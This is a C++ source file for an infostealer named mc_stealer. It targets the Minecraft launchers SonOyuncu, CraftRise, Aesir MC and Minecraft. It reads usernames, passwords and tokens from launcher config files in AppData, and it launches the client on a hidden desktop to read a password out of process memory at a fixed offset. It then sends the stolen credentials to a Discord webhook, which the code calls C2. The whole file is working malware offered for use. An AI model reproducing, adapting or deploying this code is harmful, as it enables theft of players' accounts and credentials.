#include "mcclient.h"
#include "discord.h"
#include "utils.h"
#include <windows.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <winhttp.h>
#include <string>
#include <fstream>
#include <chrono>
#include <iostream>
#include <sstream>
#include <vector>

#pragma comment(lib, "winhttp.lib")

namespace mc_stealer {

// ─────────────────────────────────────────────
//  HELPERS
// ─────────────────────────────────────────────

static std::string extract_json_value(const std::string& json, const std::string& key) {
    std::string searchKey = "\"" + key + "\":";
    size_t pos = json.find(searchKey);
    if (pos == std::string::npos) return "";
    pos += searchKey.length();
    while (pos < json.length() && (json[pos] == ' ' || json[pos] == '\t')) pos++;
    if (pos >= json.length()) return "";
    if (json[pos] == '"') {
        pos++;
        size_t endPos = json.find('"', pos);
        if (endPos == std::string::npos) return "";
        return json.substr(pos, endPos - pos);
    }
    return "";
}

static DWORD get_process_id(const std::string& processName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);
    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (_stricmp(pe32.szExeFile, processName.c_str()) == 0) {
                CloseHandle(hSnapshot);
                return pe32.th32ProcessID;
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return 0;
}

static DWORD_PTR get_module_base(DWORD processId, const std::string& moduleName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, processId);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;
    MODULEENTRY32 me32;
    me32.dwSize = sizeof(MODULEENTRY32);
    if (Module32First(hSnapshot, &me32)) {
        do {
            if (_stricmp(me32.szModule, moduleName.c_str()) == 0) {
                CloseHandle(hSnapshot);
                return (DWORD_PTR)me32.modBaseAddr;
            }
        } while (Module32Next(hSnapshot, &me32));
    }
    CloseHandle(hSnapshot);
    return 0;
}

// ─────────────────────────────────────────────
//  MC LAUNCHER TARGET DEFINITION
// ─────────────────────────────────────────────

struct MCTarget {
    std::string name;
    std::string folder;
    std::string exe_name;
    std::string config_file;
    DWORD_PTR   password_offset;
    int         embed_color;
    std::string emoji;
};

// ─────────────────────────────────────────────
//  STEAL SINGLE MC TARGET
// ─────────────────────────────────────────────

static bool steal_single_target(const MCTarget& target) {
    auto startTime = std::chrono::high_resolution_clock::now();

    char appdata[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata);
    std::string basePath = std::string(appdata) + "\\" + target.folder;
    std::string configPath = basePath + "\\" + target.config_file;
    std::string exePath = basePath + "\\" + target.exe_name;

    std::cout << "[DEBUG] " << target.name << " Path: " << basePath << std::endl;

    if (GetFileAttributesA(basePath.c_str()) == INVALID_FILE_ATTRIBUTES ||
        GetFileAttributesA(configPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
        std::cout << "[!] " << target.name << " not installed, skipping." << std::endl;
        return false;
    }

    bool hasExe = (GetFileAttributesA(exePath.c_str()) != INVALID_FILE_ATTRIBUTES);

    std::ifstream file(configPath);
    if (!file.is_open()) {
        std::cout << "[!] Cannot open " << target.name << " config" << std::endl;
        return false;
    }
    std::string content((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
    file.close();

    std::cout << "[DEBUG] " << target.name << " config: " << content.substr(0, 200) << std::endl;

    std::string username = extract_json_value(content, "userName");
    if (username.empty()) username = extract_json_value(content, "username");
    if (username.empty()) username = extract_json_value(content, "user");
    if (username.empty()) username = extract_json_value(content, "name");
    if (username.empty()) username = extract_json_value(content, "email");

    std::cout << "[DEBUG] " << target.name << " Username: " << username << std::endl;

    if (username.empty()) {
        std::cout << "[!] " << target.name << " username empty" << std::endl;
        return false;
    }

    std::string password;

    if (hasExe && target.password_offset != 0) {
        DWORD pid = get_process_id(target.exe_name);
        bool wasRunning = (pid != 0);
        std::cout << "[DEBUG] " << target.name << " process running: " << (wasRunning ? "Yes" : "No") << std::endl;

        if (!wasRunning) {
            std::cout << "[*] Starting " << target.exe_name << " in hidden desktop..." << std::endl;
            HDESK hOriginalDesktop = GetThreadDesktop(GetCurrentThreadId());
            HDESK hNewDesktop = CreateDesktopA("MCHidden", NULL, NULL, 0, GENERIC_ALL, NULL);
            if (hNewDesktop) {
                if (SetThreadDesktop(hNewDesktop)) {
                    STARTUPINFOA si = {sizeof(si)};
                    PROCESS_INFORMATION pi;
                    si.lpDesktop = (LPSTR)"MCHidden";
                    si.dwFlags = STARTF_USESHOWWINDOW;
                    si.wShowWindow = SW_HIDE;

                    if (CreateProcessA(exePath.c_str(), NULL, NULL, NULL, FALSE,
                                      CREATE_NEW_CONSOLE, NULL, basePath.c_str(), &si, &pi)) {
                        std::cout << "[DEBUG] " << target.name << " process started. PID: " << pi.dwProcessId << std::endl;
                        Sleep(8000);
                        pid = pi.dwProcessId;
                        CloseHandle(pi.hThread);
                        CloseHandle(pi.hProcess);
                    }
                    SetThreadDesktop(hOriginalDesktop);
                }
                CloseDesktop(hNewDesktop);
            }
        }

        if (pid != 0) {
            DWORD_PTR baseAddress = get_module_base(pid, target.exe_name);
            std::cout << "[DEBUG] " << target.name << " Base: 0x" << std::hex << baseAddress << std::dec << std::endl;

            if (baseAddress != 0) {
                DWORD_PTR passwordAddress = baseAddress + target.password_offset;
                HANDLE hProcess = OpenProcess(PROCESS_VM_READ | PROCESS_TERMINATE, FALSE, pid);
                if (hProcess) {
                    unsigned char passwordBuffer[65] = {0};
                    SIZE_T bytesRead;
                    if (ReadProcessMemory(hProcess, (LPCVOID)passwordAddress, passwordBuffer, 64, &bytesRead)) {
                        for (int i = 0; i < 64; i++) {
                            if (passwordBuffer[i] == '\0') break;
                            if (passwordBuffer[i] >= 32 && passwordBuffer[i] != 127)
                                password += (char)passwordBuffer[i];
                        }
                        std::cout << "[DEBUG] " << target.name << " password extracted: " << password << std::endl;
                    }

                    if (!wasRunning) {
                        TerminateProcess(hProcess, 0);
                        Sleep(500);
                    }
                    CloseHandle(hProcess);
                }
            } else if (!wasRunning) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
                if (h) { TerminateProcess(h, 0); CloseHandle(h); }
            }
        }
    }

    if (password.empty()) {
        password = extract_json_value(content, "password");
        if (password.empty()) password = extract_json_value(content, "pass");
        if (password.empty()) password = extract_json_value(content, "token");
        if (password.empty()) password = extract_json_value(content, "accessToken");
        if (password.empty()) password = extract_json_value(content, "session");
        if (!password.empty()) {
            std::cout << "[DEBUG] " << target.name << " password found in config" << std::endl;
        }
    }

    auto endTime = std::chrono::high_resolution_clock::now();
    std::chrono::duration<double> elapsed = endTime - startTime;
    double elapsedSeconds = elapsed.count();

    std::cout << "[*] Sending " << target.name << " data to webhook..." << std::endl;

    char timeBuffer[32];
    sprintf(timeBuffer, "%.2f", elapsedSeconds);
    std::string timeStr = std::string(timeBuffer) + " seconds";
    std::string timestamp = utils::get_current_timestamp();

    std::stringstream ss;
    ss << "👤 <b>User:</b> <code>" << username << "</code>\n";
    if (!password.empty()) {
        ss << "🔑 <b>Pass/Token:</b> <code>" << password << "</code>\n";
    } else {
        ss << "❌ <b>Password:</b> <i>Not extracted (process lock)</i>\n";
    }
    ss << "⏱️ <b>Time:</b> <code>" << timeStr << "</code>";

    bool sent = discord::send_message(ss.str(), "Minecraft_" + target.name);

    if (sent) {
        std::cout << "[✓] " << target.name << " data sent to C2!" << std::endl;
    } else {
        std::cout << "[!] Failed to send " << target.name << " data to C2!" << std::endl;
    }

    return sent;
}

// ─────────────────────────────────────────────
//  MAIN ENTRY POINT
// ─────────────────────────────────────────────

void steal_mc_accounts() {
    std::cout << "[*] Starting MC Account Stealer (SonOyuncu / CraftRise / Aesir MC)..." << std::endl;

    std::vector<MCTarget> targets = {
        {
            "SonOyuncu",
            ".sonoyuncu",
            "sonoyuncuclient.exe",
            "config.json",
            0x1EBBB0,
            5814783,
            "\\uD83C\\uDFAE"
        },
        {
            "CraftRise",
            ".craftrise",
            "craftriseclient.exe",
            "config.json",
            0x1EBBB0,
            16744576,
            "\\u2694\\uFE0F"
        },
        {
            "Aesir MC",
            ".aesirmc",
            "aesirmcclient.exe",
            "config.json",
            0x1EBBB0,
            10181046,
            "\\uD83D\\uDEE1\\uFE0F"
        },
        {
            "Minecraft",
            ".minecraft",
            "",
            "launcher_accounts.json",
            0,
            5750373,
            "\\u26CF\\uFE0F"
        },
    };

    int found = 0;
    for (const auto& target : targets) {
        if (steal_single_target(target)) {
            found++;
        }
    }

    if (found == 0) {
        std::cout << "[!] No MC launcher accounts found." << std::endl;
    } else {
        std::cout << "[✓] " << found << " MC account(s) stolen and sent!" << std::endl;
    }
}

} // namespace mc_stealer
